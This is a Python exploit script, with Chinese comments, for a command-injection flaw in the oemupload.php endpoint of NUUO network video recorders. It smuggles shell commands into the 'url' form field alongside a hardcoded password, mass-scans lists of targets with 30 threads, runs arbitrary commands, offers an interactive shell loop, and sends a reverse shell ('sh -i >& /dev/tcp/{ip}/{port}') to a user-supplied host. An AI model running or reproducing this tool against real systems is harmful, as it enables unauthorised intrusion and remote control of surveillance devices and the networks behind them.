import argparse
import re
import textwrap
from http.client import responses
from multiprocessing.dummy import Pool
import requests
import warnings
import urllib3
from urllib3.exceptions import InsecureRequestWarning


# 构建请求头
headers = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    # Content-Type 不需要手动设置，requests 会自动生成正确的 boundary
}

# 构建文件和数据
files = {
    'file': ('33.php', '1', 'audio/mp3')  # 文件名, 文件内容, MIME类型
}

data = {
    'pwd': 'nvrmini2260',
    'url': ';id;'
}


def main():
    # 关闭警告
    urllib3.disable_warnings(InsecureRequestWarning)
    warnings.filterwarnings("ignore")

    banner = r"""
             __   .__             .__ 
            |__|  |__|    ______  |__|
            |  |  |  |   /  ___/  |  |
            |  |  |  |   \___ \   |  |
        /\__|  |  |__|  /____  >  |__|
        \______|             \/       

            """
    print(banner)

    parser = argparse.ArgumentParser(description='NUUO oemupload.php 存在命令执行',
                                     formatter_class=argparse.RawDescriptionHelpFormatter,
                                     epilog=textwrap.dedent("实例：python3 1.py -u http://www.baidu.com"))
    parser.add_argument("-u", "--url", dest="url", help="请输入待检测的URL")
    parser.add_argument("-f", "--file", dest="file", help="请输入一行一个URL的文件地址")
    parser.add_argument("-c", "--exec", dest="exec", help="请输入命令",nargs=argparse.REMAINDER)
    parser.add_argument("-s", "--shell", dest="shell", help="输入I获取shell,输入R反弹shell",)

    args = parser.parse_args()
    if args.exec:
        args.exec = " ".join(args.exec)  #用于处理命令中间有空格的问题

    urls = []  # 空列表，接收文件中的url

    if args.url:
        if args.url and args.exec:
            RCE(update(args.url),args.exec)
        elif args.url and args.shell:
            shell(update(args.url),args.shell)
        else:
            check(update(args.url))
    elif args.file:              #批量检测入口
        try:
            with open(args.file, 'r+') as f:
                for i in f:
                    i = i.strip()
                    urls.append(update(i))
            pool = Pool(30)
            pool.map(check, urls)
        except Exception as e:
            print(e)
    else:
        print('请输入参数')


#处理没有协议头的url
def update(domain):
    if 'http' in domain:
        return domain
    else:
        return f'http://{domain}'

#用于检测漏洞
def check(domain):
    url = f'{domain}/oemupload.php'
    try:
        response = requests.post(url, headers=headers, data=data,files=files ,verify=False, timeout=5)
        if 'uid' in response.text and response.status_code == 200:
            print(f'[+] {domain} 存在漏洞')
        else:
            print(f'[-] {domain} 不存在漏洞')
    except Exception as e:
        print(f'[!] {domain} 检测出现错误')

def RCE(domain,exec):
    url = f'{domain}/oemupload.php'
    data_shell = {
        'pwd': 'nvrmini2260',
        'url': f';{exec};'
    }
    try:
        response = requests.post(url,headers=headers,files=files,data=data_shell,verify=False,timeout=5)
        context = response.text
        pattern = r'^.*?(?=<br)'
        match = re.search(pattern, context, re.DOTALL)

        if match:
            result = match.group(0)
            # print("提取的内容:")
            # print(repr(result))  # 使用 repr 显示原始内容
            # print("---")
            print(result)
        else:
            print("未找到匹配的内容")
    except Exception as e:
        print(f'命令执行出错')

def shell(domain,shell):
    url = f'{domain}/oemupload.php'

    if shell == 'I':
        while 1:
            exec = input('shell#')
            data_shell = {
                'pwd': 'nvrmini2260',
                'url': f';{exec};'
            }
            response = requests.post(url, headers=headers, files=files, data=data_shell, verify=False, timeout=5)
            context = response.text
            pattern = r'^.*?(?=<br)'
            match = re.search(pattern, context, re.DOTALL)

            if match:
                result = match.group(0)
                # print("提取的内容:")
                # print(repr(result))  # 使用 repr 显示原始内容
                # print("---")
                print(result)
            else:
                print("未找到匹配的内容")
    elif shell == 'R':
        ip = input('请输入IP:')
        port = input('请输入port:')
        data_shell = {
            'pwd': 'nvrmini2260',
            'url': f';sh -i >& /dev/tcp/{ip}/{port} 0>&1;'
        }
        response = requests.post(url, headers=headers, files=files, data=data_shell, verify=False)



if __name__ == '__main__':
    main()